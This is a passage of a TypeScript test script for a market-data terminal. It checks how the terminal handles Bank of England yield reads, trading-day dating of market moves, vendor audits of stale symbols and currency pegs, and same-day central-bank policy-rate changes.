    await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 });
    // An hour on: the whole curve is held for its 6 hours; the round asks the 14-day file alone.
    setClock('2026-12-07T19:31:00Z'); boeAsked.length = 0;
    const g = await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 }).catch((e: any) => ({ error: e.message }));
    ok(boeAsked.length === 1 && /[?&]SeriesCodes=IUDMNPY&/.test(boeAsked[0].url) && /[?&]Datefrom=23\/Nov\/2026&/.test(boeAsked[0].url) && boeAsked[0].ua === USER_AGENT,
      'the hourly round asks the Bank of England for IUDMNPY alone, from 14 days back (23/Nov/2026 on 7 Dec), under the terminal’s own User-Agent', boeAsked);
    ok(!g.stale && !g.problem && g.latest?.date === '2026-12-03' && ten(g.latest) === 4.1402 && g.tenRecent?.length === 11 && g.tenRecent[0].value === 4.1402 && g.tenRecent.at(-1)?.date === '2026-10-31',
      'the 14-day file’s closes are taken in (CRLF): the newest, 3 Dec 2026 at 4.1402, is the UK’s latest 10-year close; older days come from the whole curve held', { stale: g.stale, problem: g.problem, latest: g.latest?.date, tenRecent: g.tenRecent?.map((x: any) => `${x.date} ${x.value}`) });
    // September: both reads write the month "Sep" (Node's en-GB short month is "Sept", which the database does not take).
    setClock('2027-09-21T12:00:00Z'); await clearKey('curve:GBR:v2'); await clearKey('curve:GBR:recent'); boeAsked.length = 0;
    await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 }).catch(() => null);
    ok(boeAsked.length === 2 && boeAsked.some((x) => /SeriesCodes=IUDMNPY&/.test(x.url) && /Datefrom=07\/Sep\/2027&/.test(x.url)) && boeAsked.some((x) => /SeriesCodes=IUDSNPY,/.test(x.url) && /Datefrom=06\/Sep\/2026&/.test(x.url)) && !boeAsked.some((x) => /Sept/.test(x.url)) && boeAsked.every((x) => x.ua === USER_AGENT),
      'in September both reads (the 14-day file and the whole curve’s 380 days) write “Sep”, and both go out under the terminal’s User-Agent', boeAsked);
  } finally {
    (globalThis as any).Date = RealDate; NET.resetHosts();
    await CA.pendingWrites(); await clearKey('curve:GBR:recent'); await clearKey('curve:GBR:v2'); fs.writeFileSync(cacheFile('curve:GBR:v2'), heldFull);
    boeFull = null; boeRecent = boeDefault;
  }
  // The database's "Access denied" page (made up; it answered so on 2 Dec 2026): the round uses the whole
  // curve's closes, is not current, and names the refusal, never "an older copy" (nit 17a).
  const denied = fxMk('boe-access-denied.madeup.html');
  boeRecent = () => ({ status: 200, body: denied, type: 'text/html' }); boeAsked.length = 0;
  await MW.checkMarkets({ now: T0 + 61_000 + 42 * 60_000, maxAgeSec: 540 });
  const ukProblems = MW._test.tally().problems.filter((p: string) => p.startsWith('GBR'));
  const full = await M.yieldCurve('GBR');
  const gDenied = await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 });
  ok(boeAsked.length === 1 && ukProblems.length === 1 && /^GBR 10-year yield: the Bank of England’s database refused the request \(Access denied\): the 10-year closes come from the whole curve, read \d{4}-\d\d-\d\d \d\d:\d\d UTC$/.test(ukProblems[0]) && !MW._test.tally().problems.some((p: string) => /older copy/.test(p)),
    'the 14-day read answered with the database’s “Access denied” page: the round is not current and names the refusal, not “an older copy”', MW._test.tally().problems);
  ok(gDenied.stale && JSON.stringify(gDenied.tenRecent) === JSON.stringify(full.tenRecent) && gDenied.latest.date === full.latest.date && /refused the request \(Access denied\)/.test(gDenied.problem || ''),
    'its recent closes are the whole curve’s', { tenRecent: gDenied.tenRecent, full: full.tenRecent });
  // Any other page is described by what came instead, in both reads' parsers too.
  const other = '<!DOCTYPE html><html><head><title>Service unavailable</title></head><body><p>The service is busy. Please try again later.</p></body></html>';
  await clearKey('curve:GBR:recent'); boeRecent = () => ({ status: 200, body: other, type: 'text/html' });
  const gOther = await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 });
  const thrown = (f: () => unknown) => { try { f(); return ''; } catch (e: any) { return e.message as string; } };
  ok(gOther.stale && /^The Bank of England database answered with a web page instead of data \(Service unavailable\): the 10-year closes come from the whole curve/.test(gOther.problem || '')
    && /^the Bank of England’s database refused the request \(Access denied\)$/.test(thrown(() => M.parseBoeCurve(denied))) && /^The Bank of England database answered with a web page instead of data \(Service unavailable\)$/.test(thrown(() => M.parseBoeSeries(other, 'IUDMNPY'))),
    'another page is described in whatCameInstead’s words; the whole curve’s parser and the series parser say the same', { problem: gOther.problem, curve: thrown(() => M.parseBoeCurve(denied)), series: thrown(() => M.parseBoeSeries(other, 'IUDMNPY')) });
  // Another table (the Bank Rate file a stub once served for every database address) is not the 10-year's.
  await clearKey('curve:GBR:recent'); boeRecent = () => ({ status: 200, body: fxMk('boe-iudbedr.csv'), type: 'application/csv' });
  const gTable = await M.tenYearRecent('GBR', { maxAgeSec: 3300, grace: 0 });
  ok(gTable.stale && /^The Bank of England database answered with another table \(DATE,IUDBEDR\), not IUDMNPY alone: the 10-year closes come from the whole curve/.test(gTable.problem || ''),
    'a CSV of another series (Bank Rate) is not taken for the 10-year: the answer must start with the header DATE,IUDMNPY', gTable.problem);
  boeRecent = boeDefault; await clearKey('curve:GBR:recent');
}
// A normal night: the last check was ten minutes before midnight in London, when Yahoo's own change for the
// day was −0.89%; the bars give that day −1.09% close to close (another close time). The first check after
// midnight does not measure the watched day again from its bar: only days the checks never saw are walked back.
{
  const fx = { symbol: 'JPY=X', currency: 'JPY', tz: 'Europe/London', gmtoffset: 0, type: 'CURRENCY' };
  const night = MW.dayMoves({ ...fx, time: '2026-12-01T00:04:00Z', price: 151.70, changePct: 0.03, points: [{ t: '2026-11-27', c: 150 }, { t: '2026-11-30', c: 151.65 }, { t: '2026-12-01', c: 151.70 }] }, '2026-11-30', Date.parse('2026-12-01T00:05:00Z'), true, 'bars');
  const away = MW.dayMoves({ ...fx, time: '2026-12-03T00:04:00Z', price: 151.70, changePct: 0.03, points: [{ t: '2026-11-27', c: 150 }, { t: '2026-11-30', c: 151.65 }, { t: '2026-12-01', c: 151.65 }, { t: '2026-12-02', c: 153.50 }, { t: '2026-12-03', c: 151.70 }] }, '2026-11-30', Date.parse('2026-12-03T00:05:00Z'), true, 'bars');
  ok(night.moves.map((m: any) => m.day).join() === '2026-12-01' && away.moves.map((m: any) => m.day).join() === '2026-12-01,2026-12-02,2026-12-03' && away.moves.find((m: any) => m.day === '2026-12-02')?.pct < -1,
    'a currency’s day already watched (the last check’s) is not measured again from its bar after midnight; the days the checks never saw are', { night: night.moves.map((m: any) => [m.day, m.pct.toFixed(2)]), away: away.moves.map((m: any) => [m.day, m.pct.toFixed(2)]) });
}
changeFor = () => undefined;

// Fifteen trading days off: the last ten one by one, the rest in one summary.
const last16 = weekdays(16);
CH.kvSet(MW.LAST_KV, { ...CH.kvGet(MW.LAST_KV, {}), '^GDAXI': { day: last16[0], at: new Date(Date.parse(`${last16[0]}T20:00:00Z`)).toISOString() } });
closesFor = (s) => s === '^GDAXI' ? Array.from({ length: 25 }, (_, i) => 100 * Math.pow(0.97, Math.max(0, i - 9))) : Array(25).fill(s.endsWith('=X') ? 1 : 100);
await fresh(); await SC._test.tick(T0 + 61_000 + 50 * 60_000); await SC._test.idle();
const dax = CH.recentChanges({ kinds: ['market'], limit: 500 }).filter((c: any) => c.key.startsWith('mkt:^GDAXI:'));
const daxDays = [...new Set(dax.map((c: any) => c.key.split(':')[2]))];
const summary = CH.recentChanges({ kinds: ['market'], limit: 500 }).filter((c: any) => c.key.startsWith('mkt:older:'));
ok(daxDays.length === MW.CATCH_UP.tradingDays && summary.length === 1 && /more move/.test(summary[0].title) && summary[0].entityIds.includes('country:DEU'), `after fifteen trading days off: the last ${MW.CATCH_UP.tradingDays} days one by one and the older ones in one summary`, { days: daxDays.length, summary: summary.map((c: any) => c.title) });

// A long absence in a turbulent market: every share index of the set fell on each of the three days missed
// (more moves than the cap). The 20 largest are recorded one by one, marked late; the others are in one
// summary; nothing floods.
{
  const many = set.indices.map((b: any) => b.symbol).filter((x: string) => !['^GSPC', '^N225', '^GDAXI', '^FTSE'].includes(x));
  const d = weekdays(5);
  const drop = (i: number, k: number) => 2 + i * 0.1 + k * 0.03; // % fall of index i on missed day k (1-3)
  closesFor = (x) => { const i = many.indexOf(x); if (i < 0) return Array(25).fill(x.endsWith('=X') ? 1 : 100); const a1 = 100 * (1 - drop(i, 1) / 100), a2 = a1 * (1 - drop(i, 2) / 100), a3 = a2 * (1 - drop(i, 3) / 100); return [...Array(21).fill(100), a1, a2, a3, a3]; };
  changeFor = () => undefined;
  CH.kvSet(MW.LAST_KV, { ...CH.kvGet(MW.LAST_KV, {}), ...Object.fromEntries(many.map((x: string) => [x, { day: d[0], at: new Date(Date.parse(`${d[0]}T20:00:00Z`)).toISOString() }])) });
  await new Promise((r) => setTimeout(r, 20)); const since = new Date().toISOString();
  await fresh(); await MW.checkMarkets({ now: T0 + 45 * 60_000, maxAgeSec: 540 });
  const made = CH.recentChanges({ since, kinds: ['market'], limit: 1000 });
  const mine = made.filter((c: any) => many.some((x: string) => c.key.startsWith(`mkt:${x}:`)));
  const all = many.flatMap((x: string, i: number) => [1, 2, 3].map((k) => ({ g: `mkt:${x}:${d[k]}`, pct: drop(i, k) }))).sort((a: any, z: any) => z.pct - a.pct);
  const expected = new Set(all.slice(0, MW.CATCH_UP.lateMoves).map((e: any) => e.g));
  const sum = made.filter((c: any) => c.key.startsWith('mkt:older:'));
  const rest = all.length - MW.CATCH_UP.lateMoves;
  ok(all.length > MW.CATCH_UP.lateMoves && MW.CATCH_UP.lateMoves === 20 && mine.length === 20 && mine.every((c: any) => expected.has(c.grp) && /Found after the terminal was not running/.test(c.detail || '')) && sum.length === 1 && sum[0].title.startsWith(`${rest} more moves of the main markets`) && /the 20 largest moves of the last 10 trading days are listed one by one/.test(sum[0].detail || ''),
    `after time off with ${all.length} moves of ${many.length} share indices: the 20 largest are recorded one by one, marked late; the other ${rest} in one summary (no flood)`, { recorded: mine.length, missing: [...expected].filter((g) => !mine.some((c: any) => c.grp === g)), summary: sum.map((c: any) => c.title) });
  const n = CH.recentChanges({ kinds: ['market'], limit: 1000 }).length;
  await fresh(); await MW.checkMarkets({ now: T0 + 55 * 60_000, maxAgeSec: 540 });
  ok(CH.recentChanges({ kinds: ['market'], limit: 1000 }).length === n, 'and the next round records none of them again');
  closesFor = (x) => Array(25).fill(x.endsWith('=X') ? 1 : 100);
}

// A failing quote source: no move, the round is not fresh, retried within 5 minutes.
yahooDown = true; await fresh(); NET.resetHosts();
await SC._test.tick(T0 + 61_000 + 60 * 60_000); await SC._test.idle();
const down = SC.jobStatus('market-watch');
ok(down?.lastOutcome === 'stale' && /Not current/.test(down.detail || '') && down.retryAt && Date.parse(down.retryAt) - (T0 + 61_000 + 60 * 60_000) <= 5 * 60_000 + 1000, 'Yahoo failing: the round says so, is not fresh, and is tried again within 5 minutes', { outcome: down?.lastOutcome, retryAt: down?.retryAt, detail: down?.detail });
yahooDown = false; NET.resetHosts();
SC._test.reset(); SC._test.unpin();

// Trading days. A real answer of Sunday 29 Nov 2026 at 22:12 New York time: Brent in its Sunday-evening
// session, Yahoo's change (+0.74%) already measured from Friday's close: Monday's move, not Sunday's.
console.log('Trading days: futures’ evening sessions, the weekend, bars stamped in summer');
const real = M.parseSpark(JSON.parse(fs.readFileSync(path.join('scripts/fixtures/markets', 'yahoo-spark-sunday-evening.json'), 'utf8')));
const bz = real['BZ=F'];
const bzMoves = MW.dayMoves(bz, '2026-11-27', Date.parse('2026-11-30T03:23:00Z'), false, false).moves;
ok(bz?.type === 'FUTURE' && bz.tz === 'America/New_York' && bz.points.at(-1)?.t === '2026-11-30' && !bz.points.some((p: any) => p.t === '2026-11-29') && bzMoves.at(-1)?.day === '2026-11-30' && near(bzMoves.at(-1).pct, 0.738, 1e-3),
  'a future quoted in its Sunday-evening session: the move is dated Monday, the trading day it belongs to (the bar still trading too), with Yahoo’s change', { type: bz?.type, points: bz?.points.map((p: any) => p.t), move: bzMoves.at(-1) });
ok(real['EUR=X']?.points.at(-1)?.t === '2026-11-30' && real['^GSPC']?.points.at(-1)?.t === '2026-11-27', 'a currency keeps the London date of its bars; a share index its own date', [real['EUR=X']?.points.at(-1), real['^GSPC']?.points.at(-1)]);
ok(M.tradingDay(Date.parse('2026-06-01T04:00:00Z'), { tz: 'America/New_York', gmtoffset: -18000, type: 'FUTURE' }) === '2026-06-01' && M.tradingDay(Date.parse('2026-06-01T23:00:00Z'), { tz: 'Europe/London', gmtoffset: 0, type: 'CURRENCY' }) === '2026-06-02'
  && M.tradingDay(Date.parse('2026-12-04T22:00:00Z'), { tz: 'America/New_York', type: 'FUTURE' }) === '2026-12-04' && M.tradingDay(Date.parse('2026-11-29T11:00:00Z'), { tz: 'Asia/Riyadh', type: 'INDEX' }) === '2026-11-29'
  && M.tradingDay(Date.parse('2026-11-29T22:30:00Z'), { tz: 'Europe/London', type: 'CURRENCY' }) === '2026-11-30',
  'bars stamped at local midnight in summer keep their date in winter (New York futures, London currencies); a Friday settlement stays Friday; a Sunday session in Riyadh stays Sunday; a currency quoted on Sunday evening is Monday’s');
// Through the job's round: an evening move of a future, then the same session after midnight.
{
  const fut = set.futures.some((b: any) => b.symbol === 'CL=F') ? 'CL=F' : set.futures[0].symbol;
  const wd30 = weekdays(30); const W1 = [...wd30].reverse().find((d) => [2, 3, 4, 5].includes(new Date(`${d}T12:00:00Z`).getUTCDay()))!;
  const W = new Date(Date.parse(`${W1}T12:00:00Z`) - DAYMS).toISOString().slice(0, 10);
  const eve = Date.parse(`${W}T23:40:00Z`); // 18:40 in New York in winter, 19:40 in summer: the evening session
  closesFor = (s) => Array(25).fill(s.endsWith('=X') ? 1 : 100); lagFor = (s) => (s === fut ? wd30.length - 1 - wd30.indexOf(W1) : 0);
  metaFor = (s) => (s === fut ? { instrumentType: 'FUTURE', exchangeTimezoneName: 'America/New_York', gmtoffset: -18000 } : {});
  timeFor = (s) => (s === fut ? eve : undefined); changeFor = (s) => (s === fut ? 2.6 : undefined);
  CH.kvSet(MW.LAST_KV, { ...CH.kvGet(MW.LAST_KV, {}), [fut]: { day: W, at: new Date(Date.parse(`${W}T21:00:00Z`)).toISOString() } });
  const pegMsg = () => B.vendorAudit().find((i: any) => i.category === 'peg-drift')?.message;
  await fresh(); await MW.checkMarkets({ now: eve + 5 * 60_000, maxAgeSec: 540 });
  const peg1 = pegMsg();
  const evening = CH.getChange(`mkt:${fut}:${W1}:up:2`);
  ok(!!evening && /on /.test(evening.title) && !CH.getChange(`mkt:${fut}:${W}:up:2`), `a future’s 2.6% move in its evening session (${W}, 18:40 New York time) is the next trading day’s (${W1}), not the evening’s date`, { evening: evening?.key, wrong: !!CH.getChange(`mkt:${fut}:${W}:up:2`) });
  const nMkt = CH.recentChanges({ kinds: ['market'], limit: 500 }).length;
  timeFor = (s) => (s === fut ? Date.parse(`${W1}T05:20:00Z`) : undefined); changeFor = (s) => (s === fut ? 2.7 : undefined);
  await fresh(); await MW.checkMarkets({ now: Date.parse(`${W1}T05:30:00Z`), maxAgeSec: 540 });
  ok(CH.recentChanges({ kinds: ['market'], limit: 500 }).length === nMkt && !CH.getChange(`mkt:${fut}:${W}:up:2`), 'after midnight the same session’s move is not recorded again under another date');
  ok(!!peg1 && peg1 === pegMsg(), 'a stated peg off the market rate keeps the same audit words from one round to the next (the audit-to-feed job announces a finding once)', [peg1, pegMsg()]);
  metaFor = () => ({}); timeFor = () => undefined; changeFor = () => undefined; lagFor = () => 0;
}

// ───────────────────────── Vendor tables: symbols with no current price ─────────────────────────
console.log('Vendor tables: retired symbols and stated pegs');
CH.kvSet(B.SYMBOLS_KV, {
  '^MERV': { lastTrade: new Date(Date.now() - 46 * DAYMS).toISOString(), answeredAt: new Date().toISOString(), checkedAt: new Date().toISOString() },
  '^IPSA': { missingSince: new Date(Date.now() - 3 * DAYMS).toISOString(), checkedAt: new Date().toISOString() },
  'MTF=F': { lastTrade: '2025-02-06T09:12:00.000Z', answeredAt: new Date().toISOString(), checkedAt: new Date().toISOString() },
  'UX=F': { lastTrade: new Date(Date.now() - 40 * DAYMS).toISOString(), answeredAt: new Date().toISOString(), checkedAt: new Date().toISOString() },
  '^GSPC': { lastTrade: new Date().toISOString(), answeredAt: new Date().toISOString(), checkedAt: new Date().toISOString() },
});
CH.kvSet(B.PEGS_KV, { SAU: { code: 'SAR', stated: 3.75, live: 3.95, at: new Date().toISOString(), gapPct: (3.95 / 3.75 - 1) * 100, text: 'Pegged to the US dollar at 3.75 riyal per USD (since 1986)' } });
const va = B.vendorAudit();
const has = (re: RegExp, id: string) => va.some((i: any) => re.test(i.message) && i.entityId === id && i.severity === 'warning');
ok(has(/\^MERV: no trade since/, 'country:ARG') && has(/\^IPSA: Yahoo Finance has given no quote/, 'country:CHL') && has(/MTF=F: no trade since 2025-02-06/, G.listByType('commodity').find((c: any) => c.attrs?.quoteSymbol === 'MTF=F')?.id),
  'the audit lists an index with no trade for over 10 trading days, one with no answer, and a future with no trade for 60 days', va.map((i: any) => i.message));
ok(!va.some((i: any) => /UX=F|\^GSPC/.test(i.message)), 'a future 40 days without a trade (under 60) and a symbol trading today are not listed');
ok(has(/profile says “Pegged to the US dollar at 3\.75 riyal/, 'country:SAU') && /more than 2% weaker than that since \d{4}-\d{2}-\d{2}/.test(va.find((i: any) => i.category === 'peg-drift')?.message || ''), 'a stated peg more than 2% from the market rate is flagged, with the direction and since when', va.filter((i: any) => i.category === 'peg-drift'));
// A finding's words stay the same while it lasts: the hourly audit-to-feed job keys a finding by its words.
const ipsaMsg = () => B.vendorAudit().find((i: any) => /\^IPSA/.test(i.message))?.message;
const ipsa1 = ipsaMsg();
CH.kvSet(B.SYMBOLS_KV, { ...CH.kvGet(B.SYMBOLS_KV, {}), '^IPSA': { ...CH.kvGet(B.SYMBOLS_KV, {})['^IPSA'], checkedAt: new Date(Date.now() + 2 * DAYMS).toISOString() } });
CH.kvSet(B.PEGS_KV, { SAU: { ...CH.kvGet(B.PEGS_KV, {}).SAU, live: 3.97, gapPct: (3.97 / 3.75 - 1) * 100, at: new Date(Date.now() + 2 * DAYMS).toISOString(), driftSince: CH.kvGet(B.PEGS_KV, {}).SAU.at } });
const pegA = B.vendorAudit().find((i: any) => i.category === 'peg-drift')?.message;
CH.kvSet(B.PEGS_KV, { SAU: { ...CH.kvGet(B.PEGS_KV, {}).SAU, live: 3.99, gapPct: (3.99 / 3.75 - 1) * 100, at: new Date(Date.now() + 3 * DAYMS).toISOString() } });
ok(!!ipsa1 && ipsa1 === ipsaMsg() && !!pegA && pegA === B.vendorAudit().find((i: any) => i.category === 'peg-drift')?.message, 'a symbol still missing two days later, and a peg still off at another rate, keep the same words (no “last asked” date, no live rate in them)', [ipsa1, ipsaMsg(), pegA]);
// The boards: an old price is no current price.
const oldTrade = new Date(Date.now() - 46 * DAYMS).toISOString();
const staleSeries = (s: string) => ({ ...series(s, 100, 100), time: oldTrade });
W.setSharesForTest({ year: '2026', source: 'test', at: new Date().toISOString(), byIso3: { USA: 25, ARG: 0.5 } });
const ixSyms = (await W.gdpRanking()).slice(0, B.INDEX_ECONOMIES).map((r: any) => r.iso3).filter((i: string) => B.SHARE_INDICES[i]).map((i: string) => B.SHARE_INDICES[i].symbol);
for (let i = 0; i < ixSyms.length; i += 20) await CA._test.forget(`spark:1y:1d:${ixSyms.slice(i, i + 20).join(',')}`);
seedSpark(ixSyms, (s) => (s === '^MERV' ? staleSeries(s) : series(s, 100, 110)));
const ib = await B.indexBoard();
const merv = ib.rows.find((r: any) => r.symbol === '^MERV');
ok(merv?.unavailable && merv.reason === `No current price (last trade ${oldTrade.slice(0, 10)})` && merv.last === undefined, 'the index board shows “no current price (last trade …)” instead of an old level as current', merv);
const mtf = staleSeries('MTF=F');
for (let i = 0; i < futures.length; i += 20) await CA._test.forget(`spark:1y:1d:${futures.slice(i, i + 20).join(',')}`);
seedSpark(futures, (s) => (s === 'MTF=F' ? { ...mtf, time: '2025-02-06T09:12:00.000Z' } : series(s, 50, 55)));
const cb = await M.commodityBoard();
const mtfRow = cb.rows.find((r: any) => r.symbol === 'MTF=F');
ok(mtfRow?.unavailable && mtfRow.reason === 'No current price (last trade 2025-02-06)' && mtfRow.price === undefined, 'and so does the commodity board for a contract last traded in February 2025', mtfRow);

// ───────────────────────── Policy rates the day they apply (job 'policy-rates'), and the BIS's later reading ─────────────────────────
console.log('Same-day policy rates: one move, one change, whichever source reads it first');
const CB = await imp('server/centralBanks.ts');
const fxm = (f: string) => fs.readFileSync(path.join('scripts/fixtures/markets', f), 'utf8');
const official: Record<string, () => { status: number; body: string; headers?: Record<string, string> }> = {};
const officialAsked: string[] = [];
const csvPlus = (csv: string, rows: string[]) => csv.trimEnd() + '\n' + rows.join('\n') + '\n';
const FED_DAY = '2026-12-10', ECB_DAY = '2026-12-17', BOC_DAY = '2026-12-10';
let fedU = fxm('fred-dfedtaru.csv'), fedL = fxm('fred-dfedtarl.csv'), ecbCsv = fxm('ecb-dfr.csv'), bocJson = JSON.parse(fxm('boc-v39079.json')), rbaStatus = 200;
const routeOfficial = (url: string) => {
  if (url.includes('fredgraph.csv?id=DFEDTARU')) return { status: 200, body: fedU };
  if (url.includes('fredgraph.csv?id=DFEDTARL')) return { status: 200, body: fedL };
  if (url.includes('data-api.ecb.europa.eu/service/data/FM/D.U2.EUR.4F.KR.DFR.LEV')) return { status: 200, body: ecbCsv };
  if (url.includes('bankofcanada.ca/valet/observations/V39079')) return { status: 200, body: JSON.stringify(bocJson) };
  // The market watch's UK 10-year reads (IUDMNPY, the whole curve) go to its own stub above; the Bank Rate file answers only Bank Rate.
  if (url.includes('bankofengland.co.uk/boeapps/database/_iadb-fromshowcolumns.asp') && !/SeriesCodes=IUDBEDR(&|$)/.test(url)) return undefined;
  if (url.includes('bankofengland.co.uk/boeapps/database/_iadb-fromshowcolumns.asp')) return { status: 200, body: fxm('boe-iudbedr.csv') };
  if (url.includes('rba.gov.au/statistics/tables/csv/f1-data.csv')) return rbaStatus === 200 ? { status: 200, body: fxm('rba-f1.csv'), headers: { 'last-modified': 'Mon, 30 Nov 2026 21:59:26 GMT' } } : { status: rbaStatus, body: 'error' };
  return undefined;
};
const sparkFetch = globalThis.fetch;
globalThis.fetch = (async (u: any, init?: any) => {
  const url = String(u?.url || u);
  const o = routeOfficial(url);
  if (o) { officialAsked.push(url); return new Response(o.body, { status: o.status, headers: { 'content-type': 'text/plain', ...(o.headers || {}) } }); }
  return sparkFetch(u, init);
}) as any;
const officialKeys = M.OFFICIAL_RATES.map((o: any) => `rate-official:${o.area}`);
const freshOfficial = async () => { for (const k of officialKeys) await clearKey(k); };
// The BIS's latest readings, as the central-bank job keeps them.
await CA._test.forget('bis:policy:latest');
seed('bis:policy:latest', Object.fromEntries(['USA', 'GBR', 'CAN', 'AUS', ...M.EURO_AREA].map((iso: string) => [iso, { value: 2.5, date: '2026-11-24', bank: 'test', area: M.EURO_AREA.includes(iso) ? 'XM' : iso.slice(0, 2), stale: false }])));
const bisOld = M.parseBisDaily(fxm('bis-cbpol-five.csv'));
const bisAreas = (extra: Record<string, [string, number][]>) => { const csv = fxm('bis-cbpol-five.csv').trimEnd() + '\n' + Object.entries(extra).flatMap(([a, rows]) => rows.map(([t, v]) => `${a},${t},${v}`)).join('\n') + '\n'; return M.parseBisDaily(csv); };
const NOWR = Date.parse('2026-12-01T12:00:00Z');
ok(CB.recordRateMoves(bisOld, {}, NOWR).baseline === true, 'the central-bank job’s first BIS reading is its starting point');
await freshOfficial();
const r0 = await MW.checkOfficialRates({ now: NOWR, maxAgeSec: 3300 });
ok(r0.recorded === 0 && r0.baseline.length === 5 && !r0.problems.length && r0.lines.some((l: string) => /^Fed 3\.75–4\.00% since 17 Sep 2026/.test(l)) && r0.lines.some((l: string) => /^ECB 2\.50% since 16 Sep 2026/.test(l)), 'the first reading of the five banks’ own series is the starting point: nothing announced; the Fed’s range and the ECB’s rate as they stand', r0);
const usDays = (from: string, to: string, u: number, l: number) => { const out: [string, string][] = []; for (let t = Date.parse(`${from}T00:00:00Z`); t <= Date.parse(`${to}T00:00:00Z`); t += DAYMS) { const d = new Date(t).toISOString().slice(0, 10); out.push([`${d},${u.toFixed(2)}`, `${d},${l.toFixed(2)}`]); } return out; };
// The Fed cuts by 25 bp, in effect from 10 Dec: FRED has the new range the next morning.
const cut = usDays('2026-12-01', FED_DAY, 4, 3.75).map((x, i, a) => (i === a.length - 1 ? [`${FED_DAY},3.75`, `${FED_DAY},3.50`] : x));
fedU = csvPlus(fxm('fred-dfedtaru.csv'), cut.map((x) => x[0])); fedL = csvPlus(fxm('fred-dfedtarl.csv'), cut.map((x) => x[1]));
await freshOfficial();
const r1 = await MW.checkOfficialRates({ now: NOWR, maxAgeSec: 3300, lastSuccessAt: NOWR - 3600_000 });
const fedKey = `rate:USA:${FED_DAY}:3.625`;
const fed = CH.getChange(fedKey);
ok(r1.recorded === 1 && fed?.kind === 'rate' && fed.sourceId === 'fred' && fed.grp === `rate:USA:${FED_DAY}` && /target range by 25 bp to 3\.50–3\.75% \(mid-point 3\.625%\)/.test(fed.title) && fed.importance === 9 && fed.entityIds.includes('country:USA'),
  'FRED’s new range gives one rate change the day it is read: the key the BIS’s reading of the move will have (the mid-point, the day it applies)', { r1: r1.recorded, fed });
ok(/the BIS’s policy rates, which the terminal also reads, give the same move days later/.test(fed?.detail || '') && fed.at.startsWith(FED_DAY), 'its detail names the source and says the BIS reading follows; it is dated by the day the rate applies', fed?.detail);
const sdr = M.sameDayPolicyRate('US');
ok(sdr?.value === 3.625 && sdr.since === FED_DAY && sdr.sourceId === 'fred' && sdr.upper === 3.75 && sdr.lower === 3.5, 'sameDayPolicyRate gives the calendar the Fed’s new rate and the day it applies, from FRED', sdr);
const bisLater = bisAreas({ US: [['2026-12-01', 3.875], [FED_DAY, 3.625], ['2026-12-11', 3.625]] });
const b1 = CB.recordRateMoves(bisLater, {}, NOWR + 7 * DAYMS);
ok(b1.found === 1 && b1.recorded === 0 && CH.getChange(fedKey)?.sourceId === 'fred' && CH.recentChanges({ kinds: ['rate'], limit: 50 }).filter((c: any) => c.grp === `rate:USA:${FED_DAY}`).length === 1, 'the BIS’s later reading of the same move records nothing: one move, one change', b1);
// The other order: the BIS publishes the ECB's hike first, then the ECB's own series is read.
const b2 = CB.recordRateMoves(bisAreas({ US: [['2026-12-01', 3.875], [FED_DAY, 3.625], ['2026-12-11', 3.625]], XM: [['2026-12-01', 2.5], [ECB_DAY, 2.75], ['2026-12-18', 2.75]] }), {}, NOWR + 14 * DAYMS);
const ecbKey = `rate:XM:${ECB_DAY}:2.75`;
ok(b2.recorded === 1 && CH.getChange(ecbKey)?.sourceId === 'bis-policy', 'the BIS reading first: the central-bank job records the ECB’s hike', b2);
ecbCsv = csvPlus(fxm('ecb-dfr.csv'), Array.from({ length: 17 }, (_, i) => { const d = new Date(Date.parse('2026-12-02T00:00:00Z') + i * DAYMS).toISOString().slice(0, 10); return `FM.D.U2.EUR.4F.KR.DFR.LEV,${d},${d >= ECB_DAY ? '2.75' : '2.5'}`; }));
await freshOfficial();
const r2 = await MW.checkOfficialRates({ now: NOWR + 14 * DAYMS, maxAgeSec: 3300, lastSuccessAt: NOWR + 14 * DAYMS - 3600_000 });
ok(r2.recorded === 0 && CH.getChange(ecbKey)?.sourceId === 'bis-policy' && CH.recentChanges({ kinds: ['rate'], limit: 50 }).filter((c: any) => c.grp === `rate:XM:${ECB_DAY}`).length === 1, 'then the ECB’s own series has the same move: nothing more is recorded', r2);
// The Bank of Canada a business day or two later, before the BIS.
bocJson = { ...bocJson, observations: [...bocJson.observations, ...['2026-11-30', '2026-12-01', '2026-12-02', '2026-12-03', '2026-12-04', '2026-12-07', '2026-12-08', '2026-12-09'].map((d) => ({ d, V39079: { v: '2.50' } })), { d: BOC_DAY, V39079: { v: '2.25' } }] };
await freshOfficial();
const r3 = await MW.checkOfficialRates({ now: NOWR + 15 * DAYMS, maxAgeSec: 3300, lastSuccessAt: NOWR + 15 * DAYMS - 3600_000 });
const bocKey = `rate:CAN:${BOC_DAY}:2.25`;
const b3 = CB.recordRateMoves(bisAreas({ US: [['2026-12-01', 3.875], [FED_DAY, 3.625], ['2026-12-11', 3.625]], XM: [['2026-12-01', 2.5], [ECB_DAY, 2.75], ['2026-12-18', 2.75]], CA: [['2026-12-01', 2.5], [BOC_DAY, 2.25], ['2026-12-14', 2.25]] }), {}, NOWR + 21 * DAYMS);
ok(r3.recorded === 1 && CH.getChange(bocKey)?.sourceId === 'boc-policy-rate' && b3.recorded === 0 && CH.getChange(bocKey)?.importance === 7, 'the Bank of Canada’s cut from its own series first; the BIS’s reading after it adds nothing', { r3: r3.recorded, b3 });
// The RBA's table failing: the round is not fresh and names it; the others still read.
rbaStatus = 500; await freshOfficial(); NET.resetHosts();
const r4 = await MW.checkOfficialRates({ now: NOWR + 15 * DAYMS, maxAgeSec: 3300 });
ok(r4.problems.some((p: string) => /Reserve Bank of Australia/.test(p)) && r4.lines.length === 4, 'one bank’s series failing (the RBA’s table): the round names it, is not fresh, and the other four are read', r4.problems);
const policyRhythm = /id: 'policy-rates'[\s\S]*?rhythm: '([^']*)'/.exec(fs.readFileSync('server/marketWatch.ts', 'utf8'))?.[1] || '';
ok(!!policyRhythm && !/calendar/i.test(policyRhythm) && (CH.kvGet('rates:last', null) !== null) && !(await imp('server/db.ts')).all("SELECT k FROM kv WHERE k LIKE 'rates:hist:%'").length,
  'the policy-rates job says what it does: no calendar in its rhythm (nothing in the calendar reads its readings), and no rates:hist kept after its runs; rates:last stays for the central-bank job', { rhythm: policyRhythm });
rbaStatus = 200; NET.resetHosts();
